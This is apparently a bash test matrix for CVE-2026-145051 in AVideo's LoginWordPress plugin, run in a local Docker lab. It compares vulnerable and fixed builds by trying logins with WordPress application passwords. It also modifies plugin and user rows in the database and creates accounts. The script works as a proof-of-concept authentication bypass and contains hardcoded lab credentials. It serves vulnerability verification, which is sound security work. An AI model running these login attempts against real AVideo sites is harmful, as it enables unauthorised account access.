#!/usr/bin/env bash
# One-line-per-case matrix for CVE-2026-145051. Run after ./lab.sh.
set -u
cd "$(dirname "$0")"
source .env.lab

AV=http://$HOST_IP:18081
AVF=http://$HOST_IP:18082
APP=OSC2W7VSb0QsAkprIgGyajOS
APP_NV=6CqSBVCTH8x4KYPr5PsSajiM
APP_NG=A3ixseS8CwtBsTCBq0HvOFF6
DBV=(docker exec av-db mariadb -h127.0.0.1 -uavideo -pavideopw avideo -N -B)
DBF=(docker exec av-db mariadb -h127.0.0.1 -uavideo -pavideopw avideo_fixed -N -B)

wpcli(){ docker run --rm --network avlab --volumes-from av-wp --env-file "$PWD/wp.env" \
  wordpress:cli-php8.2 wp "$@" --allow-root; }

local_login(){ curl -s -X POST --data-urlencode "user=$1" --data-urlencode "pass=$2" \
  "$AV/objects/login.json.php" | python3 -c 'import sys,json;d=json.load(sys.stdin);print("HIT" if d.get("isLogged") else "MISS")'; }
wp_login(){ curl -s -X POST -H "Origin: $1" -H "Referer: $1/" \
  --data-urlencode "WPuser=$2" --data-urlencode "WPpass=$3" \
  "$1/plugin/LoginWordPress/view/login.json.php" | python3 -c 'import sys,json;d=json.load(sys.stdin);print("HIT admin" if d.get("isAdmin") else ("HIT" if d.get("isLogged") else "MISS"))'; }
binding(){ "${DBF[@]}" -e "SELECT FROM_BASE64(externalOptions) FROM users WHERE user='$1';" 2>/dev/null | grep -oE '18080:[0-9]+' | tail -1; }
row(){ printf '%-34s %s\n' "$1" "$2"; }

echo "=== CVE-2026-145051 matrix (20261208 clean lab) ==="
row "V1 local admin / local pass" "$(local_login admin AdminLocalPass123)"
row "V2 local admin / wrong pass" "$(local_login admin wrong)"
row "V4 WP admin + apppass" "$(wp_login "$AV" admin "$APP")"
row "V6 WP admin / wrong pass" "$(wp_login "$AV" admin wrongpass)"
row "V7 WP user missing" "$(wp_login "$AV" nosuchuser "$APP")"

"${DBV[@]}" -e 'UPDATE plugins SET status="inactive" WHERE dirName="LoginWordPress";' >/dev/null
row "V9 plugin inactive" "$(wp_login "$AV" admin "$APP")"
"${DBV[@]}" -e 'UPDATE plugins SET status="active" WHERE dirName="LoginWordPress";' >/dev/null

"${DBV[@]}" -e 'UPDATE plugins SET object_data=JSON_SET(object_data,"$.customWordPressSiteSavePassword",false) WHERE dirName="LoginWordPress";' >/dev/null
row "V10 savePassword=false" "$(wp_login "$AV" newvictim "$APP_NV")"
row "V10 direct local with apppass" "$(local_login newvictim "$APP_NV")"
"${DBV[@]}" -e 'UPDATE plugins SET object_data=JSON_SET(object_data,"$.customWordPressSiteSavePassword",true) WHERE dirName="LoginWordPress";' >/dev/null

"${DBV[@]}" -e 'UPDATE users SET status="i" WHERE user="newvictim";' >/dev/null
row "V12 avideo user status=i" "$(wp_login "$AV" newvictim "$APP_NV")"
"${DBV[@]}" -e 'UPDATE users SET status="a" WHERE user="newvictim";' >/dev/null

"${DBV[@]}" -e 'UPDATE plugins SET object_data="{}" WHERE dirName="LoginWordPress";' >/dev/null
row "V13 customWordPressSite empty" "$(wp_login "$AV" admin "$APP")"
"${DBV[@]}" -e 'UPDATE plugins SET object_data="{\"customWordPressSite\":\"http://192.168.204.127:18080/\",\"customWordPressSiteSavePassword\":true}" WHERE dirName="LoginWordPress";' >/dev/null

row "F1 29.9.0 same admin" "$(wp_login "$AVF" admin "$APP")"
row "F3 29.9.0 new user" "$(wp_login "$AVF" newguy "$APP_NG") $(binding newguy)"
NG2=$(wpcli user application-password create newguy pilot-matrix --porcelain | tr -d '\r')
row "F4 second app password" "$(wp_login "$AVF" newguy "$NG2") $(binding newguy)"

"${DBF[@]}" -e 'UPDATE plugins SET status="inactive" WHERE dirName="LoginWordPress";' >/dev/null
row "F5 29.9.0 disabled + admin" "$(wp_login "$AVF" admin "$APP")"
wpcli user create disabled2 disabled2@lab.local --user_pass=Disabled2Pass --role=subscriber >/dev/null 2>&1 || true
D2=$(wpcli user application-password create disabled2 pilot-matrix --porcelain | tr -d '\r')
row "F6 disabled + new user" "$(wp_login "$AVF" disabled2 "$D2") $(binding disabled2)"

"${DBF[@]}" -e 'UPDATE plugins SET status="active", object_data=JSON_SET(object_data,"$.customWordPressSiteSavePassword",false) WHERE dirName="LoginWordPress";' >/dev/null
wpcli user create fixed2 fixed2@lab.local --user_pass=Fixed2Pass --role=subscriber >/dev/null 2>&1 || true
F2=$(wpcli user application-password create fixed2 pilot-matrix --porcelain | tr -d '\r')
row "F7 29.9.0 savePassword=false" "$(wp_login "$AVF" fixed2 "$F2") $(binding fixed2)"

wpcli user create legacy1 legacy1@lab.local --user_pass=LegacyWpLogin --role=subscriber >/dev/null 2>&1 || true
LAPP=$(wpcli user application-password create legacy1 pilot-matrix --porcelain | tr -d '\r')
HASH=$(docker exec av-fixed php -r "require '/var/www/html/videos/configuration.php'; echo encryptPassword(\"$LAPP\");" 2>/dev/null | tail -1)
"${DBF[@]}" -e "DELETE FROM users WHERE user='legacy1'; INSERT INTO users (user,password,email,name,isAdmin,status,channelName,emailVerified,created,modified) VALUES ('legacy1','$HASH','legacy1@lab.local','legacy1',0,'a','legacy1',1,NOW(),NOW());" >/dev/null
row "F8 legacy local pass = WP apppass" "$(wp_login "$AVF" legacy1 "$LAPP") $(binding legacy1)"

wpcli user create victim@lab.local victim@lab.local --user_pass=EmailVariantPass --role=subscriber >/dev/null 2>&1 || true
EAPP=$(wpcli user application-password create victim@lab.local pilot-matrix --porcelain | tr -d '\r')
row "EMAIL WP username = victim email" "$(wp_login "$AV" victim@lab.local "$EAPP") (new account, not victim)"
echo "=== done ==="
